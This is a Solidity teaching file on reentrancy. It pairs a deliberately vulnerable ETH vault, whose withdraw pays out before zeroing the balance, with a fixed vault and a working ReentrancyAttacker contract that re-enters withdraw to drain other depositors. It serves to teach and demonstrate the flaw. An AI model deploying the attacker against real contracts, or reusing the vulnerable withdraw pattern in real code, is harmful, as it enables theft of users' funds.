// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @notice Minimal shared interface so one attacker can target both vaults.
interface IVault {
    function deposit() external payable;
    function withdraw() external;
    function balances(address user) external view returns (uint256);
}

/// @title VulnerableVault
/// @notice INTENTIONALLY VULNERABLE — for education / PoC only. Do not deploy.
/// @dev Bug: `withdraw` sends ETH before zeroing the caller's balance
///      (interaction before effect), so a receiving contract can re-enter
///      `withdraw` and drain funds belonging to other depositors.
contract VulnerableVault is IVault {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        require(msg.value > 0, "zero deposit");
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing to withdraw");

        // BUG: external call happens while `balances[msg.sender]` is still
        // set, so `receive()` on the caller can call `withdraw` again.
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");

        balances[msg.sender] = 0;
    }
}

/// @title SafeVault
/// @notice Fixed version: checks-effects-interactions plus a reentrancy guard.
contract SafeVault is IVault {
    mapping(address => uint256) public balances;
    bool private _locked;

    modifier nonReentrant() {
        require(!_locked, "reentrant call");
        _locked = true;
        _;
        _locked = false;
    }

    function deposit() external payable {
        require(msg.value > 0, "zero deposit");
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing to withdraw");

        // Effect before interaction: even without the guard, a re-entrant
        // call would see a zero balance.
        balances[msg.sender] = 0;

        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");
    }
}

/// @title ReentrancyAttacker
/// @notice Deposits a small amount, then re-enters `withdraw` from
///         `receive()` for as long as the vault can pay out again.
contract ReentrancyAttacker {
    IVault public immutable vault;
    uint256 public depositAmount;

    constructor(IVault _vault) {
        vault = _vault;
    }

    function attack(uint256 amount) external {
        depositAmount = amount;
        vault.deposit{value: amount}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= depositAmount) {
            vault.withdraw();
        }
    }
}
